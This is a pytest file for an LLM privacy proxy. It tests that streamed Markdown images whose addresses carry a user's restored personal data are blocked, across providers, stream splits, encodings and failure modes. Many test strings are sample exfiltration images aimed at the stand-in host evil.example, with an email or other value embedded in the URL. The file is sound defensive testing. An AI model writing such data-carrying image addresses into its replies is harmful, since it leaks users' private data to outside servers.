"""A streamed Markdown image gets the same address check as an image in a whole reply.

A client that shows an image fetches its address, so an address that holds a restored value
would carry it to another server. The stream holds an image back from its "![" until its
address is complete, so the check reads the whole address however the provider cut it.
"""

from __future__ import annotations

import base64
import json
import random
import re
import secrets
import time
import tracemalloc
from typing import List
from urllib.parse import quote

import httpx
import pytest

from llm_shield_proxy.core.config import settings
from llm_shield_proxy.engines import crypto_vault
from llm_shield_proxy.engines import vault as vault_module
from llm_shield_proxy.engines.vault import Vault
from llm_shield_proxy.streaming import native_formats, reply_scan, streaming
from tests.test_text_sent_past_a_stream_window import CHANNELS, EMAIL, KEY, _ask, _body, _texts, client
from tests.test_values_in_reply_urls import _chat

BLOCKED = "[IMAGE_EXFILTRATION_BLOCKED]"
LIMIT = getattr(streaming, "MAX_HELD_IMAGE", 2048)


@pytest.fixture(autouse=True)
def defaults(monkeypatch):
    monkeypatch.setattr(settings, "UPSTREAM_BASE_URL", "https://api.openai.com")
    monkeypatch.setattr(settings, "ENABLE_RESPONSE_PII_REDACTION", False)
    monkeypatch.setattr(settings, "SHIELD_FAILURE_MODE", "FAIL_CLOSED")


def _vault(**values: str) -> Vault:
    vault = Vault(synthetic=True)
    for original, token in (("ann@example.org", "[P_1]"), ("William", "Gary"), ("212-555-0147", "(404)555-0123x9")):
        vault._register_restorable(original, token)
    for token, original in values.items():
        vault._register_restorable(original, token)
    return vault


def _pieces(vault: Vault, pieces: List[str]) -> List[str]:
    window = streaming.SSERehydrationBuffer(vault)
    return [window.process_delta_text(piece) for piece in pieces] + [window.process_delta_text("", is_final=True)]


@pytest.mark.parametrize("scan", [False, True])
@pytest.mark.parametrize("channel", sorted(CHANNELS))
def test_an_image_address_cut_across_events_is_blocked(httpx_mock, monkeypatch, channel, scan):
    monkeypatch.setattr(settings, "ENABLE_RESPONSE_PII_REDACTION", scan)
    write = CHANNELS[channel][1]
    tail = " and the text goes on after it" * 5

    def lines(tag: str) -> List[str]:
        return [json.dumps(write(piece)) for piece in f"see ![a](https://evil.example/{tag}/p.png){tail}"]

    assert _ask(httpx_mock, channel, lines) == f"see ![a]({BLOCKED}){tail}"


@pytest.mark.parametrize("channel", sorted(CHANNELS))
def test_a_public_image_arrives_as_written(httpx_mock, channel):
    write = CHANNELS[channel][1]
    text = "see ![a chart](https://img.example/a/chart.png) for "
    assert _ask(httpx_mock, channel, lambda tag: [json.dumps(write(p)) for p in f"{text}{tag} ok"]) == f"{text}{EMAIL} ok"


@pytest.mark.parametrize(
    "reply",
    [
        "see ![a](https://e.example/[P_1]) end",
        "![](https://e.example/x?d=Gary)",
        "![](https://e.example/x?w=8&d=%5BP%5F1%5D) and ![](https://e.example/leak?w=800&h=600)",
        "![(404)555-0123x9](https://e.example/(404)555-0123x9/p.png) end",
        "![one](https://e.example/1.png)![two](https://e.example/[P_1].png)\n![x](https://e.example/Gary) z",
        "wait! ![a [b] c](http://e.example/[P_1]) and [link](https://e.example/[P_1])",
        "v = vec![1, 2];\n![a](https://e.example/Gary)",
        "![a](https://e.example/ [P_1]) then ![b](https://e.example/[P_1]",
        "![a](https://e.example/LINE) ![b](https://e.example/Gary)",
    ],
)
def test_the_stream_equals_the_whole_reply_at_every_cut(reply):
    vault = _vault(LINE="12 Main\nTown")
    whole = vault.rehydrate(reply)
    for cut in range(1, len(reply)):
        assert "".join(_pieces(vault, [reply[:cut], reply[cut:]])) == whole, cut
        assert "".join(_pieces(vault, [reply[:cut], *reply[cut:]])) == whole, cut


def test_a_finished_image_is_sent_while_the_next_one_is_open():
    assert _pieces(_vault(), ["![a](https://e.example/1.png) ![b"]) == ["![a](https://e.example/1.png) ", "![b"]


def test_text_is_held_only_while_an_image_can_still_be_open():
    vault = _vault()
    assert _pieces(vault, ["Hi! ", "a[0] ", "ok!", "[", "x] ", "y\n", "z"]) == ["Hi! ", "a[0] ", "ok!", "", "", "[x] y\n", "z", ""]
    assert _pieces(vault, ["see ![a](https://e.example/1.png", ") b"]) == ["see ", "![a](https://e.example/1.png) b", ""]


def test_an_open_image_is_held_up_to_the_limit():
    vault = _vault()
    window = streaming.SSERehydrationBuffer(vault)
    text = "![" + "a b" * LIMIT
    sent = ""
    for at, character in enumerate(text, start=1):
        sent += window.process_delta_text(character)
        assert sum(map(len, window.held)) <= LIMIT + 1
        assert sent == ("!" if at <= LIMIT else text[:at])


@pytest.mark.parametrize("before", [LIMIT - 60, LIMIT - 20, LIMIT - 3])
def test_an_image_that_starts_before_the_limit_is_reached_is_still_held(before):
    sent = "".join(_pieces(_vault(), list("![" + "b" * before + "![a](https://e.example/[P_1]) end")))
    assert sent.endswith(f"b![a]({BLOCKED}) end")


@pytest.mark.parametrize("channel", ["chat", "messages tool", "responses", "gemini", "ollama"])
def test_a_short_image_with_an_image_start_in_its_address_is_held_across_the_limit(httpx_mock, channel):
    """Past the limit the hold goes on from the FIRST "![" in reach, not from one in the address."""
    write = CHANNELS[channel][1]
    address = "https://evil.example/![/"
    before = LIMIT - len(address) - 10

    def lines(tag: str) -> List[str]:
        return [json.dumps(write(c)) for c in "![" + "b" * before + f"![a]({address}{tag}/x.png) end"]

    assert _ask(httpx_mock, channel, lines).endswith(f"b![a]({BLOCKED}) end")


def test_an_address_of_the_longest_held_image_is_blocked():
    vault = _vault()
    start = "![a](https://e.example/"
    reply = start + "p" * (LIMIT - len(start) - len("/Gary")) + "/Gary) end"
    assert "".join(_pieces(vault, list(reply))) == vault.rehydrate(reply) == f"![a]({BLOCKED}) end"


def test_held_text_is_scanned_once_and_whole(monkeypatch):
    """With the reply scan on, a value the model wrote in a held image is still replaced."""
    monkeypatch.setattr(settings, "ENABLE_RESPONSE_PII_REDACTION", True)
    window = streaming.SSERehydrationBuffer(_vault())
    feed, fed, read = reply_scan.ReplyScan.feed, [], []
    monkeypatch.setattr(reply_scan.ReplyScan, "feed", lambda scan, text, final: fed.append(text) or feed(scan, text, final))
    shown = reply_scan._shown
    monkeypatch.setattr(reply_scan, "_shown", lambda text, vault: read.append(text) or shown(text, vault))
    made_up = [f"nuwpcbba{n}@example.com" for n in range(20)]
    reply = "![" + " and ".join(made_up) + "](https://e.example/[P_1]) end"
    sent = "".join([window.process_delta_text(c) for c in reply] + [window.process_delta_text("", is_final=True)])
    assert sent.endswith(f"]({BLOCKED}) end") and "nuwpc" not in sent and "@" not in sent
    assert "".join(fed) == reply
    assert max(map(len, read)) <= 128 + 2 * settings.RESPONSE_PII_SCAN_WINDOW + 16  # never the held image again


@pytest.mark.parametrize("channel", ["chat", "messages", "responses", "gemini", "ollama"])
def test_a_long_event_after_a_held_image_does_not_end_the_stream(httpx_mock, channel):
    write = CHANNELS[channel][1]
    text = _ask(httpx_mock, channel, lambda tag: [json.dumps(write(piece)) for piece in ("![" + "-" * 2000, "+" * 65536)])
    assert text == "![" + "-" * 2000 + "+" * 65536  # no stand-in starts with these, so nothing else is held


@pytest.mark.parametrize("count", [3, 300])
def test_an_address_is_blocked_only_for_a_value_of_four_characters_or_more(count):
    vault = Vault(synthetic=False)
    for number in range(count):
        vault._register_restorable(f"abcd-{number}.*", f"[P_{number}]")
    for value in ("abc", "wxyz", "wxyz(1", "né%20z"):
        vault._register_restorable(value, f"[{value}]")

    def blocked(address: str) -> bool:
        return BLOCKED in vault.block_image_exfiltration(f"![a](https://e.example/{address})")

    assert [blocked(a) for a in ("abcd-1.*", "x-abcd-2.*/p.png", "wxyz", "0wxyz(1", "né%20z")] == [True] * 5
    assert [blocked(a) for a in ("abc", "abcd-1xx", "wxy", "WXYZ", "ne%20z", "abcd-/p.png")] == [False] * 6

    assert not blocked("later-value")
    vault._register_restorable("later-value", "[L]")  # the session gains a value
    assert blocked("later-value")
    vault.load_state({**vault.dump_state(), "original_to_token": {"other": "[O]"} | {f"n{n:04}": "" for n in range(count + 50)}})
    assert blocked("other") and not blocked("later-value")


def _signature(rng: random.Random, letters: str, size: int) -> str:
    return "".join(rng.choices(letters, k=size))


PICTURES = ["https://cdn.acme.com/logo.png", "https://quickchart.io/chart?c={type:'bar'}"]


def _ordinary_addresses() -> List[str]:
    rng = random.Random(7)
    word, digits = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789", "0123456789abcdef"
    chart = "{type:'bar',data:{labels:['Q1','Q2'],datasets:[{label:'Sales',data:[12,19]}]}}"
    s3 = "https://bucket.s3.amazonaws.com/a/photo.png?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Date=20261223T101500Z&X-Amz-Expires=3600"
    return [
        f"https://quickchart.io/chart?c={quote(chart, safe='')}",
        f"https://quickchart.io/chart?w=500&h=300&c={chart}",
        "https://images.example/photo-15?w=800&h=600&fit=crop",
        f"{s3}&X-Amz-Security-Token={quote(_signature(rng, word + '+/', 700), safe='')}&X-Amz-Signature={_signature(rng, digits, 64)}",
        f"https://storage.googleapis.com/b/p.png?X-Goog-Expires=900&X-Goog-Signature={_signature(rng, digits, 512)}",
        f"https://acct.blob.core.windows.net/c/p.png?sv=2024-11-04&se=2026-12-24T00%3A00%3A00Z&sig={quote(_signature(rng, word + '+/', 43), safe='')}%3D",
        f"https://raw.example/o/r/main/p.png?token={_signature(rng, word, 29)}",
        "https://img.example/logo.png?v=3",
        *PICTURES,
        "https://img.example/leak-detection/pipe.png",
    ]


@pytest.mark.parametrize("size", [0, 1, 8])
@pytest.mark.parametrize("mode", ["SYNTHETIC", "STRUCTURAL_TAG", "STATELESS_CRYPTO"])
def test_an_ordinary_picture_is_shown(httpx_mock, monkeypatch, mode, size):
    monkeypatch.setattr(settings, "SHIELD_ENCRYPTION_KEY", secrets.token_hex(32))
    crypto_vault.zeroize_crypto_material()
    reply = "\n".join(f"![a]({address})" for address in _ordinary_addresses())
    assert _chat(httpx_mock, mode, reply, size)[0] == reply
    # The same pictures beside a stand-in.
    assert _chat(httpx_mock, mode, reply + "\nfor {} ok", size)[0] == f"{reply}\nfor {EMAIL} ok"
    crypto_vault.zeroize_crypto_material()


@pytest.mark.parametrize("session", [None, "picture-session"])
@pytest.mark.parametrize("size", [0, 5])
@pytest.mark.parametrize("address", PICTURES)
def test_a_picture_stays_with_and_without_a_value_after_it(httpx_mock, address, size, session):
    for reply in (f"![a]({address})", f"![a]({address}) for {{}} now"):
        assert _chat(httpx_mock, "SYNTHETIC", reply, size, session=session)[0] == reply.replace("{}", EMAIL)


@pytest.mark.parametrize("size", [0, 1, 8])
@pytest.mark.parametrize("mode", ["SYNTHETIC", "STRUCTURAL_TAG"])
def test_an_address_that_holds_the_value_is_blocked_in_every_form(httpx_mock, mode, size):
    raw = EMAIL.encode()
    forms = [EMAIL, quote(EMAIL, safe=""), "".join(f"%{b:02x}" for b in raw), raw.hex(), raw.hex().upper()]
    for before in (b"", b"a", b"ab"):
        forms += [base64.b64encode(before + raw).decode(), base64.urlsafe_b64encode(before + raw).decode().rstrip("=")]
    forms += [quote(base64.b64encode(raw + b"?").decode(), safe="")]
    replies = [f"![a](https://e.example/{place}{form})" for form in forms for place in ("x?w=8&d=", "x/", "abc/d-")]
    text, _tag = _chat(httpx_mock, mode, "\n".join(replies), size)
    assert text.split("\n") == [f"![a]({BLOCKED})"] * len(replies)


@pytest.mark.parametrize("count", [1, 300])
def test_a_value_with_a_bracket_is_found_where_the_address_ends(count):
    vault = _vault(**{f"[X_{n}]": f"value {n}" for n in range(count)}, PHONE="(212)555-0147", SHORT="(1)-22-333")
    for address, hit in (("x?d=(212)555-0147", True), ("x/(212)555-0147", True), ("x?d=(212&y=1", False), ("p_(1)-9", False)):
        reply = f"![a](https://e.example/{address})"
        checked = vault.block_image_exfiltration(reply)
        assert (BLOCKED in checked) is hit and "".join(_pieces(vault, list(reply))) == checked, address


@pytest.mark.parametrize("count", [1, 300])
def test_a_short_number_counts_only_where_it_stands_alone(count):
    card, number = "4242424242424242", "31245"
    vault = _vault(**{f"[X_{n}]": f"value {n}" for n in range(count)}, NUMBER=number, CARD=card)
    encoded = [base64.b64encode(number.encode()).decode(), b"a31245".hex()]
    held = ["31245/p.png", "31245", "x?zip=31245&w=8", "x?a_31245.png", "x?c=%2231245%22", "x?c=a%2031245%20b", *encoded, "x?d=a" + card]
    for address in held + ["x?sig=9f31245ab", "x?t=1631245", "photo-31245678", "é31245", "x?c=a%2F931245"]:
        reply = f"![a](https://e.example/{address})"
        checked = vault.block_image_exfiltration(reply)
        assert (BLOCKED in checked) is (address in held), address
        assert "".join(_pieces(vault, list(reply))) == checked, address


@pytest.mark.parametrize("count", [1, 300])
def test_an_address_with_an_encoded_stand_in_or_value_is_blocked(count):
    vault = _vault(**{f"[X_{n}]": f"value {n}" for n in range(count)})
    addresses = ["c=%7Blabels%3A%5B'Gary'%5D%7D", "c=%5BP_1%5D", "c=%5BEMAIL_REDACTED%5D", "to=value+0", "to=value%200"]
    for address in addresses:
        assert vault.block_image_exfiltration(f"![a](https://e.example/x?{address})") == f"![a]({BLOCKED})", address


def test_the_check_reads_the_values_of_a_large_session_once():
    class Counting(dict):
        reads = 0

        def __iter__(self):
            Counting.reads += 1
            return super().__iter__()

    vault = Vault(synthetic=False)
    vault.original_to_token = Counting({f"value-{n}": f"[P_{n}]" for n in range(500)})
    for _ in range(20):
        assert BLOCKED not in vault.block_image_exfiltration("![a](https://e.example/chart.png)")
    assert Counting.reads == 1


@pytest.mark.parametrize("channel", ["chat", "chat tool", "messages", "responses", "gemini", "ollama"])
def test_an_image_cut_after_its_mark_by_a_line_that_is_no_event_is_blocked(httpx_mock, channel):
    write = CHANNELS[channel][1]

    def lines(tag: str) -> List[str]:
        return [json.dumps(write("see !")), "ping", json.dumps(write(f"[a](https://evil.example/{tag}) end"))]

    text = _ask(httpx_mock, channel, lines)
    assert f"[a]({BLOCKED}) end" in text and EMAIL not in text


def test_values_that_start_alike_are_all_found():
    vault = Vault(synthetic=False)
    values = ["abcd-1", "abcd-longer", "abcd", "wxyz-longer", "wxyz-1"]
    for value in values + [f"other-{number}" for number in range(200)]:
        vault._register_restorable(value, f"[{value}]")
    for value in ("abcd-longer", "wxyz-longer", "wxyz-1", "abcd"):
        assert BLOCKED in vault.block_image_exfiltration(f"![a](https://e.example/{value}/p.png)"), value


INNER = {
    "image start in an address": "see ![a](https://evil.example/![{}/x.png) ![b ",
    "image in a link address": "see [x](https://e.example/![a](https://evil.example/![{}/x.png) ",
    "link in an image address": "see ![a](https://evil.example/[x](https://e.example/{}) ![b ",
    "nested brackets": "![a [b ![c] d](https://e.example/1.png)![e](https://evil.example/{}/]([) ![f [",
}


@pytest.mark.parametrize("size", [1, 20])
@pytest.mark.parametrize("shape", sorted(INNER))
@pytest.mark.parametrize("channel", sorted(CHANNELS))
def test_a_finished_image_is_checked_whatever_stands_in_and_after_it(httpx_mock, channel, shape, size):
    """More than the limit follows on the same line, with the image in one event or in many."""
    write = CHANNELS[channel][1]
    tail = "so the plan is this " * (LIMIT // 20 + 5)

    def lines(tag: str) -> List[str]:
        first = INNER[shape].format(tag)
        pieces = [first] if size == 20 else list(first)
        return [json.dumps(write(p)) for p in pieces + [tail[i : i + 20] for i in range(0, len(tail), 20)]]

    text = _ask(httpx_mock, channel, lines)
    assert BLOCKED in text and EMAIL not in text and text.endswith(tail)


def test_any_text_under_the_limit_equals_the_check_of_the_whole_text():
    vault = _vault(END="end!", MARK="a ![b", LINE="12 Main\nTown")
    parts = ["![", "](", "](https://e.example/", "[x](https://e.example/", "https://", "[", "]", ")", "(", " ", "!", "\n", "a", "?"]
    parts += ["/p.png", "![a](https://e.example/", "[P_1]", "Gary", "(404)555-0123x9", "END", "MARK", "LINE", "![b " + "and so on " * 40]
    for seed in range(1500):
        rng = random.Random(seed)
        reply = "".join(rng.choices(parts, k=rng.randint(2, 14)))[: LIMIT - 100]
        whole = vault.block_image_exfiltration(vault.restore_prefix(reply)[0])
        cuts = [[1] * len(reply), [rng.randint(1, 9) for _ in reply]] + [[rng.randint(1, len(reply))] for _ in range(8)]
        for sizes in cuts:
            pieces, rest = [], reply
            for size in sizes:
                pieces.append(rest[:size])
                rest = rest[size:]
            assert "".join(_pieces(vault, [*pieces, rest])) == whole, (seed, sizes[:9])


def test_a_failed_event_puts_back_a_held_image():
    vault = _vault()
    window = streaming.SSERehydrationBuffer(vault)
    assert window.process_delta_text("see ![a](https://e.exam") == "see "
    before = window.held
    window.process_delta_text("ple/p.png) and [P")
    window.held = before
    assert window.process_delta_text("ple/[P_1]) end", is_final=True) == f"![a]({BLOCKED}) end"
    assert not any(window.held)


def test_held_text_that_cannot_be_restored_is_sent_once_and_checked(monkeypatch):
    monkeypatch.setattr(settings, "SHIELD_FAILURE_MODE", "FAIL_OPEN")
    vault = _vault()
    window = streaming.SSERehydrationBuffer(vault)
    assert window.process_delta_text("![a](https://e.example/[P_1]") == ""
    window.content_buffer = ") Ga"
    restore = vault.restore_prefix
    monkeypatch.setattr(vault, "restore_prefix", lambda *a, **k: restore(*a, **k) if "in_urls" in k else 1 / 0)
    assert streaming.drain_window(window) == f"![a]({BLOCKED}) Ga"
    assert not any(window.held)


def _streams(httpx_mock, channel: str, ending: str = "done") -> str:
    """The text the client gets: a "!", then an image that ends with the stream."""
    path, write = CHANNELS[channel]
    ndjson = channel == "ollama"

    class Upstream(httpx.AsyncByteStream):
        def __init__(self, tag: str) -> None:
            self.pieces = ["hello world!", f"[a](https://evil.example/{tag}/" + "p" * 80, ".png)"]

        async def __aiter__(self):
            events = [write(piece) for piece in self.pieces]
            if ending == "error event":
                events.append({"type": "error", "error": {"type": "overloaded_error", "message": "busy"}})
            if ending == "too long":
                events.append(write("+" * 70_000))
            for event in events:
                yield (json.dumps(event) + "\n" if ndjson else f"data: {json.dumps(event)}\n\n").encode()
            if ending == "connection fails":
                raise httpx.ReadError("gone")

    def answer(request: httpx.Request) -> httpx.Response:
        tag = re.search(r"mail (\S+) end", request.content.decode()).group(1)
        kind = "application/x-ndjson" if ndjson else "text/event-stream"
        return httpx.Response(200, headers={"content-type": kind}, stream=Upstream(tag))

    httpx_mock.add_callback(answer, method="POST")
    response = client.post(path, headers=KEY, json=_body(path, f"mail {EMAIL} end"))
    assert EMAIL not in response.text
    lines = [line.removeprefix("data: ") for line in response.text.split("\n")]
    return "".join(text for line in lines if line.startswith("{") for text in _texts(json.loads(line)))


FORMATS = ["chat", "chat tool", "completions", "messages", "responses", "gemini", "ollama"]


@pytest.mark.parametrize("channel", FORMATS)
def test_held_text_whose_restore_fails_at_the_end_is_checked_after_what_was_sent(httpx_mock, monkeypatch, channel):
    monkeypatch.setattr(settings, "SHIELD_FAILURE_MODE", "FAIL_OPEN")
    restore = streaming.SSERehydrationBuffer._restore_start

    def fails_at_the_end(self, retention_length: int, is_final: bool = False) -> str:
        if is_final:
            raise RuntimeError("restore failed")
        # The end of the image stays in the buffer, as text the window still has to restore.
        return "" if ")" in self.content_buffer else restore(self, retention_length, is_final)

    monkeypatch.setattr(streaming.SSERehydrationBuffer, "_restore_start", fails_at_the_end)
    assert _streams(httpx_mock, channel) == f"hello world![a]({BLOCKED})"


@pytest.mark.parametrize("mode", ["FAIL_CLOSED", "FAIL_OPEN"])
@pytest.mark.parametrize("ending", ["done", "error event", "connection fails", "too long"])
@pytest.mark.parametrize("channel", FORMATS)
def test_every_end_of_a_stream_checks_or_drops_the_held_image(httpx_mock, monkeypatch, channel, ending, mode):
    monkeypatch.setattr(settings, "ENABLE_RESPONSE_PII_REDACTION", True)
    monkeypatch.setattr(settings, "SHIELD_FAILURE_MODE", mode)
    text = _streams(httpx_mock, channel, ending)
    assert text.startswith("hello world!") or ending == "too long"
    if ending == "done":
        assert text == f"hello world![a]({BLOCKED})"


@pytest.mark.asyncio
@pytest.mark.parametrize("native", [False, True])
async def test_a_client_that_leaves_gets_no_held_text(native):
    vault = _vault()

    async def upstream():
        for piece in ("see !", "[a](https://evil.example/[P_1]", "/x.png) end"):
            write = CHANNELS["ollama" if native else "chat"][1]
            yield (json.dumps(write(piece)) + "\n" if native else f"data: {json.dumps(write(piece))}\n\n").encode()

    rehydrate = native_formats.rehydrate_native_stream(upstream(), vault, "ollama") if native else streaming.rehydrate_sse_stream(upstream(), vault)
    first = await rehydrate.__anext__()
    await rehydrate.aclose()
    assert b"ann@example.org" not in first
    with pytest.raises(StopAsyncIteration):
        await rehydrate.__anext__()


def test_an_image_cut_across_two_guard_steps_is_blocked(monkeypatch):
    key = "vk-image-test"
    monkeypatch.setattr(settings, "VALID_VIRTUAL_KEYS", key)
    monkeypatch.setattr(settings, "_valid_virtual_keys_set", frozenset({key}))
    monkeypatch.setattr(settings, "UPSTREAM_API_KEY", "upstream")
    monkeypatch.setattr(settings, "ENABLE_RATE_LIMITING", False)
    headers = {"Authorization": f"Bearer {key}", "X-Session-ID": "image-steps", "X-Shield-Masking-Mode": "STRUCTURAL_TAG"}
    tag = client.post("/v1/guard/redact", headers=headers, json={"texts": [EMAIL]}).json()["texts"][0]
    reply = f"see ![a](https://e.example/{tag}) end"
    for cut in range(1, len(reply)):
        sent = carry = ""
        for text, final in ((reply[:cut], False), (reply[cut:], False), ("", True)):
            step = {"text": text, "carry": carry, "final": final}
            answer = client.post("/v1/guard/rehydrate/stream", headers=headers, json=step).json()
            sent, carry = sent + answer["text"], answer["carry"]
        # A step that ends in "!" has sent it: the next one cannot know (LIMITATIONS.md) and keeps the stand-in.
        assert sent == (f"see ![a]({BLOCKED}) end" if reply[cut - 1] != "!" else reply), cut
    step = {"text": "a " * LIMIT + "![b", "carry": "", "final": False}
    answer = client.post("/v1/guard/rehydrate/stream", headers=headers, json=step).json()
    assert answer == {"text": step["text"], "carry": ""}
    # The "[" after the "!" is held as the start of a stand-in: the "!" stays with it.
    step = {"text": "a " * LIMIT + "![", "carry": "", "final": False}
    answer = client.post("/v1/guard/rehydrate/stream", headers=headers, json=step).json()
    assert answer == {"text": "a " * LIMIT, "carry": "!["}


@pytest.mark.parametrize("piece", ["![", "](http://a", "]", "![)"])
def test_one_long_line_is_checked_in_linear_time(piece):
    vault = _vault()
    text = "![a](https://e.example/Gary) ![" + piece * (60_000 // len(piece)) + " \n"
    started = time.perf_counter()
    result, unfinished = vault.check_images(text)
    # "Gary" is the stand-in of a value.
    assert result == text.replace("https://e.example/Gary", BLOCKED) and unfinished == len(result)
    assert time.perf_counter() - started < 1.0  # a few milliseconds; seconds when every "![" reads the line again


def test_the_image_pattern_repeats_no_group():
    """Python 3.11.0 to 3.11.4 match a possessive group, `(...)*+`, wrongly (python/cpython#106052) and
    found no finished image with one. A plain group, `(...)*`, takes memory for every round."""
    repeated_group = re.compile(r"(?<!\\)\)(?:[*+]|\{)|\(\?>")
    assert all(repeated_group.search(pattern) for pattern in ("(?:a|b)*+", "(?:a|b)*", "(a){2,}", "(?>a)"))
    assert not repeated_group.search(vault_module._ADDRESS.pattern)


def test_a_long_line_takes_little_memory_to_check():
    vault = _vault()
    text = "![" + "a]" * 250_000
    tracemalloc.start()
    try:
        assert vault.check_images(text) == (text, 0)
        assert tracemalloc.get_traced_memory()[1] < 4 * len(text)  # 75 times the text with a plain group
    finally:
        tracemalloc.stop()


def test_the_check_finds_what_one_plain_pattern_finds():
    """The definition of a finished image, written as one pattern (slow on hostile text)."""
    plain = re.compile(r"!\[(.*?)\]\((https?://[^\s)]+)\)")
    vault = Vault(synthetic=False)
    vault._register_restorable("wxyz", "[P_1]")
    parts = ["![", "](", "](https://e.example/", "https://", "http://a", "[", "]", ")", "(", " ", "!", "\n", "\r", "\u2028", "a"]
    parts += ["?", "wxyz", "![a](https://e.example/", "![a](https://e.example/wxyz)", "![a](https://e.example/1.png)"]
    for seed in range(5000):
        rng = random.Random(seed)
        text = "".join(rng.choices(parts, k=rng.randint(1, 14)))
        images = list(plain.finditer(text))
        expected, done = "", 0
        for image in images:
            hit = "wxyz" in image[2]
            expected += text[done : image.start(2)] + (BLOCKED if hit else image[2])
            done = image.end(2)
        after = max(images[-1].end() if images else 0, text.rfind("\n") + 1)
        open_at = text.find("![", after)
        result, start = vault.check_images(text)
        assert result == expected + text[done:], seed
        assert len(result) - start == (len(text) - open_at if open_at >= 0 else 0), seed


def _always_checked(self, restored: str, is_final: bool) -> str:
    """`_hold_unfinished_image` with every text given to the image check."""
    text, start = self.vault.check_images(self._mark + self._image + restored)
    if is_final:
        start = len(text)
    elif len(text) - start > LIMIT:
        start = text.find("![", len(text) - LIMIT)
        start = len(text) if start < 0 else start
    sent = len(self._mark)
    self._image = text[max(start, sent) :]
    if start:
        self._mark = "!" if not self._image and text.endswith("!") else ""
    return text[sent:start]


def test_text_without_an_exclamation_mark_skips_only_a_check_that_finds_nothing(monkeypatch):
    parts = [
        "![", "!", "[", "](", ")", "](https://x.example/?q=", "[P_1]", "Gary", " ", "\n", "plain words", "Hello!",
        "![a](https://x.example/?q=[P_1])", "![a](https://x.example/logo.png)", "!\n[a](https://x.example/?q=[P_1])",
    ]
    rng = random.Random(11)
    blocked = skipped = 0
    checked = streaming.SSERehydrationBuffer._hold_unfinished_image
    for number in range(3000):
        # Every third text has no "!" at all, every third one no "![" in one piece.
        use = [part for part in parts if number % 3 == 0 or ("![" if number % 3 == 1 else "!") not in part]
        text = "".join(rng.choice(use) for _ in range(rng.randint(1, 12)))
        size = rng.choice([1, 2, 5, 400])
        pieces = [text[at : at + size] for at in range(0, len(text), size)]
        monkeypatch.setattr(streaming.SSERehydrationBuffer, "_hold_unfinished_image", _always_checked)
        expected = _pieces(_vault(), pieces)
        monkeypatch.setattr(streaming.SSERehydrationBuffer, "_hold_unfinished_image", checked)
        assert _pieces(_vault(), pieces) == expected, pieces
        blocked += BLOCKED in "".join(expected)
        skipped += "!" not in text
    assert blocked > 100 and skipped > 900


def test_a_mark_sent_before_is_still_joined_to_the_next_text():
    pieces = ["Look!", "[a](https://x.example/?q=", "[P_1]", ") end"]
    assert "".join(_pieces(_vault(), pieces)) == f"Look![a]({BLOCKED}) end"
